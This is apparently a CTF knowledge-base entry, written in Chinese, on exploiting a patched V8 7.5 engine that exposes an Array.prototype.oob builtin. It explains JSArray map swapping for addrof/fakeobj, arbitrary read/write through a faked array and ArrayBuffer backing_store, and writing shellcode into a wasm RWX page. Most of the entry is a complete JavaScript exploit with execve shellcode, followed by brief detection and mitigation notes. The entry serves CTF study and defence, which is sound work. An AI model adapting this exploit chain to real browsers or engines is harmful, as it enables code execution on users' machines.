---
id: binary-pwn-browser-v8-array-oob-builtin-map-swap-addrof-fakeobj-backingstore-wasm-shellcode
title: V8 自定义 Array.prototype.oob builtin 越界读写：oob() 读/写 elements 末尾紧邻的 JSArray map，互换对象/浮点数组 map 类型混淆得 addrof/fakeobj，伪造 JSArray 任意读写，改 ArrayBuffer backing_store + DataView 写 wasm RWX 页 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-array-oob-builtin-jsarray-map-swap-type-confusion-wasm-rwx-shellcode
tags:
- binary
- pwn
- browser
- v8
- oob
- type-confusion
- map-swap
- addrof
- fakeobj
- arraybuffer
- backing-store
- dataview
- wasm
- rwx
- shellcode
- javascript
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1313
  verified_at: '2026-12-15T22:16:42+08:00'
  notes: 已对照原文全文与01.png截图核对：ArrayOob patch、越界下标恒为 array->length()、map 互换得 leak_obj/fake_obj、tt 伪造 JSArray 任意读写、backing_store+DataView 任意写、wasm 指针链 +0x18/+0x8/+0x10/+0x88 及 xcalc 弹计算器截图均与原文一致；未本地复现，偏移依赖 V8 7.5 x64.release 堆布局
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-array-oob-builtin-map-swap-addrof-fakeobj-backingstore-wasm-shellcode/
draft: false
kb_aliases:
- Array.prototype.oob 越界读写
- ArrayOob builtin
- elements.get_scalar(length) 越界
- oob() 泄漏 JSArray map
- oob() 改写自身 map
- 互换 JSArray map 类型混淆
- leak_obj / fake_obj
- tt 数组伪造 JSArray 任意读写
- ArrayBuffer backing_store + DataView 任意写
- 浮点数组 0x7f 高地址覆写失败绕过
- wasm 导出函数 RWX 页 shellcode
---

## 一句话结论

题给 V8 patch 在 `Array.prototype` 上注册了自定义 builtin `oob`：`a.oob()` 调 `FixedDoubleArray::get_scalar(array->length())` 读出 elements 末尾后第一个 8 字节，`a.oob(v)` 用 `elements.set(array->length(), ToNumber(v))` 写同一位置——越界下标被固定为数组自身 length。在无指针压缩的 V8 7.5 x64.release d8 中，数组字面量的 elements 紧邻其 JSArray 对象，该越界槽正好是 JSArray 的 map：先用 `a.oob()` 泄出对象数组与浮点数组各自的 JSArray map，再用 `a.oob(map)` 把两者 map 互换做类型混淆，得到 `leak_obj`（addrof）与 `fake_obj`（fakeobj）；把 4 元浮点数组 `tt` 的元素区伪造为 JSArray、改其 elements 指针得任意读写；因浮点数组直接写 libc 高地址不生效，改为覆写 ArrayBuffer 的 `backing_store` 并用 DataView 写任意 8 字节；最后沿 wasm 导出函数 `+0x18 shared_info → +0x8 WasmExportedFunctionData → +0x10 instance → +0x88` 取 wasm 可执行页地址，写入 execve("/usr/bin/xcalc") shellcode 并调用导出函数弹出计算器。

## 原理

- **patch 三处**：
  - `bootstrapper.cc` 用 `SimpleInstallFunction(isolate_, proto, "oob", Builtins::kArrayOob, 2, false)` 把 `oob` 装到 `Array.prototype`；
  - `builtins-array.cc` 新增 `BUILTIN(ArrayOob)`：`len = args.length()`（含 receiver，`>2` 直接返回 undefined，即最多一个用户参数）；`Object::ToObject` 取 receiver 后强转 `JSArray`，把 `array->elements()` 强转 `FixedDoubleArray`，取 `uint32_t length = array->length()->Number()`；`len == 1`（`a.oob()`）返回 `elements.get_scalar(length)`，`len == 2`（`a.oob(v)`）把 `ToNumber(v)` 写入 `elements.set(length, value->Number())`。下标不是调用参数而是数组自身 length，所以越界位置恒为 elements 数据区末尾后第一个 8 字节；
  - `builtins-definitions.h` 注册 `CPP(ArrayOob)`；`typer.cc` 的 `JSCallTyper` 给 `kArrayOob` 返回 `Type::Receiver()`。
- **为什么越界读写落到 JSArray 的 map 上**：无指针压缩 V8 的 JSArray 为 `[map][properties][elements][length]`；其 elements 指向 `FixedArray/FixedDoubleArray`，布局 `[map][length(Smi)][element0]...`。`get_scalar(length)` 的地址 = `element0 + length*8`，即数据区之后第一个 8 字节。在本文 x64.release d8（V8 7.5.0 candidate，commit 6dc88c1）里，字面量 `[1.1,2.2,3.3,4.4]` 的 elements（0x30 字节）后紧接它自己的 JSArray：`a.oob()` 返回的 0x00001c07e15c2ed9 正是 a 的 JSArray map（PACKED_DOUBLE_ELEMENTS），而 JSArray 对象的 elements 字段又指回该 elements 数组。因此 `a.oob()` 等价于「读自己的 map」，`a.oob(m)` 等价于「把自己的 map 改成 m」。
- **类型混淆（map 互换）**：
  - `obj_all = [obj]`（PACKED_ELEMENTS）、`array_all = [1.1,2,3]`（混入 double 后为 PACKED_DOUBLE_ELEMENTS）；`obj_map = obj_all.oob()`、`float_array_map = array_all.oob()` 分别取两种 JSArray map；
  - `leak_obj(x)`：`obj_all[0]=x` 后 `obj_all.oob(float_array_map)` 把对象数组的 map 换成 double 数组 map，此时 `obj_all[0]` 按 double 读出元素槽里的对象指针位型，`ftoi` 转 BigInt，最后 `oob(obj_map)` 还原；
  - `fake_obj(addr)`：`array_all[0]=itof(addr)` 把地址位型当 double 存入浮点元素槽，`array_all.oob(obj_map)` 换成对象数组 map 后 `array_all[0]` 被当作该地址的对象引用返回，再 `oob(float_array_map)` 还原。
- **任意读写**：`tt = [float_array_map, 1.1, 1, 0xfffffff]`。`leak_obj(tt)` 得 tt 的 JSArray 地址，减 0x20 即 tt 元素槽 0 的地址（elements 起点 + 0x10 = JSArray - 0x20，因 4 元素 elements 长 0x30）；`fake_obj(leak_obj(tt)-0x20n)` 得到指向元素槽 0 的假 JSArray，其 4 个字段就是 tt 的 4 个槽：map=tt[0]=float_array_map（合法 double JSArray map）、properties=tt[1]（垃圾不用）、elements=tt[2]、length=tt[3]=0xfffffff（double 位型按 Smi 解释为约 11 亿，足够大）。把 `tt[2] = itof(addr-0x10n)` 改成「指向 addr-0x10 的假 FixedArray」后，`fake[0]` 的读写就落在 addr（带 +1 标记位指针经 V8 去标记后恰为 `addr-1` 起 8 字节，故 read_all/write_all 传址时写 `addr-0x10n`）；`read_all`/`write_all` 由此封装。
- **为何改用 ArrayBuffer `backing_store` + DataView**：按作者尝试，用浮点数组任意写覆写 libc `__free_hook` 没有成功（原文只转述「浮点数组处理 0x7f 高地址的时候会有变换」，未展开机理）。于是改任意写：`new ArrayBuffer(0x30)` + `new DataView(...)`，`leak_obj(buff)` 得 ArrayBuffer 对象地址，`+0x20` 即 `backing_store` 字段（实测 0x...00c8 处为 `0x000055555639fe70`）——用 write_all 把该字段改成目标地址，再 `dataview.setBigUint64(0, data, true)` 写入 8 字节，绕开浮点数组的直接 64 位写。
- **wasm 劫持程序流**：wasm 导出函数是一个 `JSFunction`，其 `+0x18` 是 `shared_info`；`shared_info+0x8` 是 `WasmExportedFunctionData`；`+0x10` 是 `instance`；`instance+0x88`（`telescope instance-1+0x88`）是指向 wasm 代码页的指针（`vmmap` 显示 `rwxp`）。把该地址写进新建 ArrayBuffer 的 `backing_store` 后用 DataView 覆写 shellcode，再调用导出函数 `f()` 直接执行 shellcode。文章用到的 shellcode 通过 `movabs rax, "/xcalc\0\0"; push rax; movabs rax, "/usr/bin"; push rax` 无 NUL 拼接出 `/usr/bin/xcalc` 路径后 `execve`，截图验证弹出计算器。
- **本质**：自定义 builtin 把「数组长度」当 `FixedDoubleArray` 下标且不做边界/类型检查，越界槽恰好落在相邻自身 JSArray 的 map 上，于是读 map→换 map 就等价于切换 elements 解释方式（对象指针 ↔ 双精度位型），这是无指针压缩 V8 上最直接的 addrof/fakeobj 构造；wasm 代码页可写可执行则把任意写转成代码执行。

## 触发条件

- 目标 V8 打了上述 `ArrayOob` patch（题给 diff）；release build（对对象数组调用 `oob()` 依赖 release 下 `FixedDoubleArray::cast` 不做断言）。
- 能执行任意 JS（d8 或未开沙箱的渲染进程）；版本为无指针压缩、wasm 代码页仍 RWX 的 V8 7.5.0 candidate（文中 x64.release commit 6dc88c1）。
- 堆布局满足：数组字面量分配后其 elements 紧邻自身 JSArray（文中实测 4 元素时 JSArray = elements + 0x30），使 `oob()` 的越界槽落在 JSArray 的 map；偏移需 `%DebugPrint` + pwndbg 现场确认。
- 调用 `oob()` 的数组须是带 FixedDoubleArray elements 的 JSArray；`leak_obj/fake_obj` 对对象数组调用 `oob()` 在 release 下可行。

## 利用步骤

1. 读 diff 确认 `ArrayOob` 读写下标为 `array->length()`、最多一个用户参数、receiver 强转 `JSArray`；d8 里 `a=[1,2,3,4]; a.oob()` 返回一个浮点（越界 8 字节位型）。
2. 用 `ArrayBuffer(0x10)` 的 `Float64Array`/`BigUint64Array` 写 `ftoi/itof`；`%DebugPrint`+pwndbg `x/` 确认 `[1.1,2.2,3.3,4.4]` 的 elements 后紧跟自身 JSArray（0x30）且 `a.oob()` 返回 JSArray map。
3. 定义 `obj_all=[obj]`、`array_all=[1.1,2,3]`，`obj_map = obj_all.oob()`、`float_array_map = array_all.oob()`。
4. 写 `leak_obj(x)`（换 float map 读指针位型后还原）与 `fake_obj(addr)`（写地址位型后换 obj map 取引用再还原）。
5. 定义 `tt = [float_array_map,1.1,1,0xfffffff]`，`fake_obj(leak_obj(tt)-0x20n)` 得到以 tt 元素区为体的假 JSArray，`tt[2]` 控制其 elements 指针，实现 `read_all/write_all`。
6. 浮点数组直接写 libc 高地址不生效，写 `write_dataview(addr,data)`：新建 ArrayBuffer+DataView，用 write_all 改其 `backing_store` 为 addr，再 `dataview.setBigUint64(0,data,true)`。
7. 构造最小 wasm 模块（导出 `main` 返回 42），`leak_obj(f)` 后按 `+0x18 → +0x8 → +0x10 → +0x88` 读指针链得 RWX 代码页地址；把该地址写入 DataView 所属 ArrayBuffer 的 `backing_store`，循环 `setUint32` 写入 shellcode，调用 `f()` 弹计算器验证。

## PoC

核心片段（按原文 EXP 精简，偏移依赖该版本/堆布局，需现场确认）：

```javascript
let ab = new ArrayBuffer(0x10), fl = new Float64Array(ab), ui = new BigUint64Array(ab);
function ftoi(x){ fl[0]=x; return ui[0]; }
function itof(x){ ui[0]=x; return fl[0]; }

// oob() 读取/改写 elements 末尾紧邻的 JSArray map，互换 map 得类型混淆
let obj = {"A":0x100}, obj_all = [obj], array_all = [1.1,2,3];
let obj_map = obj_all.oob();       // 对象数组 JSArray map
let float_map = array_all.oob();   // 浮点数组 JSArray map

function leak_obj(o){
  obj_all[0] = o; obj_all.oob(float_map);
  let a = obj_all[0]; obj_all.oob(obj_map);
  return ftoi(a);                  // addrof
}
function fake_obj(addr){
  array_all[0] = itof(addr); array_all.oob(obj_map);
  let a = array_all[0]; array_all.oob(float_map);
  return a;                        // fakeobj
}

// 以 tt 元素区伪造 JSArray：map=float_map, properties=1.1, elements=tt[2], length=0xfffffff
let tt = [float_map, 1.1, 1, 0xfffffff];
function read_all(addr){
  let f = fake_obj(leak_obj(tt)-0x20n);
  tt[2] = itof(addr-0x10n);
  return ftoi(f[0]);
}
function write_all(addr, data){
  let f = fake_obj(leak_obj(tt)-0x20n);
  tt[2] = itof(addr-0x10n);
  f[0] = itof(data);
}
// 浮点数组直接写 0x7f 高地址不生效：改 ArrayBuffer.backing_store(+0x20) + DataView
function write_dataview(addr, data){
  let b = new ArrayBuffer(0x30), dv = new DataView(b);
  write_all(leak_obj(b)+0x20n, addr);
  dv.setBigUint64(0, data, true);
}
// wasm 导出函数 JSFunction -> shared_info(+0x18) -> WasmExportedFunctionData(+0x8) -> instance(+0x10) -> 代码页(+0x88)
let wasmCode = new Uint8Array([0,97,115,109,1,0,0,0,1,133,128,128,128,0,1,96,0,1,127,3,130,128,128,128,0,1,0,4,132,128,128,128,0,1,112,0,0,5,131,128,128,128,0,1,0,1,6,129,128,128,128,0,0,7,145,128,128,128,0,2,6,109,101,109,111,114,121,2,0,4,109,97,105,110,0,0,10,138,128,128,128,0,1,132,128,128,128,0,0,65,42,11]);
let wm = new WebAssembly.Module(wasmCode);
let f = new WebAssembly.Instance(wm).exports.main;
let leak_f = leak_obj(f);
let p1 = read_all(leak_f+0x18n);
let p2 = read_all(p1+0x8n);
let p3 = read_all(p2+0x10n);
let code = read_all(p3+0x88n);     // rwxp wasm 代码页

let buf = new ArrayBuffer(0x100), dv = new DataView(buf);
write_all(leak_obj(buf)+0x20n, code);
let shellcode = [0x90909090,0x90909090,0x782fb848,0x636c6163,0x48500000,0x73752fb8,0x69622f72,0x8948506e,0xc03148e7,0x89485750,0xd23148e6,0x3ac0c748,0x50000030,0x4944b848,0x414c5053,0x48503d59,0x3148e289,0x485250c0,0xc748e289,0x00003bc0,0x050f00];
for (let i=0;i<shellcode.length;i++) dv.setUint32(4*i, shellcode[i], true);
f();                               // 执行 execve("/usr/bin/xcalc") shellcode
```

## 变体与关联

- **变体**：若 `oob` 的下标改为可控参数或返回值改为 BigInt，可直接大范围 OOB，不必依赖「越界槽=自身 JSArray map」的布局；本链正是利用了下标固定为 length 这一点。
- **变体**：任意写不限于 backing_store；原文作者先尝试 libc `__free_hook`/one_gadget 路线，浮点数组直接写 0x7f 高地址失败后才改用 ArrayBuffer `backing_store` + DataView。
- **变体**：控制流劫持也可换 RWX JIT 页或 ROP；开启指针压缩的 V8 需按压缩指针语义调整（本链的 addrof/fakeobj 依赖无压缩 64 位指针）。
- **关联**：[[binary-pwn-browser-v8-arraycoin-tonumber-callback-stale-elements-oob-wasm]]（同为自定义数组 builtin 得 OOB 后走 wasm shellcode）、[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]（OOB→ArrayBuffer backing_store→RWX 页）、[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]（fake array 任意读写）、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]（addrof/fakeobj 路线）、[[binary-pwn-browser-v8-wasm-lazycompile-jump-table-start-control-flow-hijack]]（wasm 代码页劫持）。
- **边界**：所有偏移（0x20、0x30、0x18/0x8/0x10/0x88）依赖具体 V8 版本与堆布局，需用 `%DebugPrint`/pwndbg 现场确认；生产 Chrome 有沙箱与后续缓解，此链属渲染进程内或 d8 层代码执行。

## 检测与防御

- **修复**：数组内建禁止绕过 `JSObject::GetElement/SetElement` 这类带 elements-kind 与边界检查的接口直接 `FixedDoubleArray::cast(...).get_scalar/set(length, ...)`；自定义/调试 builtin 不应暴露给 `Array.prototype`。
- **缓解**：启用指针压缩、V8 sandbox 与 W^X（wasm 代码页不可写）会显著抬高同类链成本；可评估 `--jitless` 或禁用 wasm。
- **检测**：JS 层关注 `Array.prototype` 上非标准函数（如 `oob`）；监控把 JSArray map 改成跨 elements-kind 的异常（对象数组带 double map 等）、wasm 导出函数对象后被写 RWX 页并立即调用的行为；崩溃报告中针对 `FixedDoubleArray` 类型断言的异常聚集。
- **调试复核**：`%DebugPrint(a)` 看 elements/map、pwndbg `x/` 确认 elements 与 JSArray 相邻及 0x30 偏移、`vmmap` 确认 wasm 代码页为 `rwxp`。
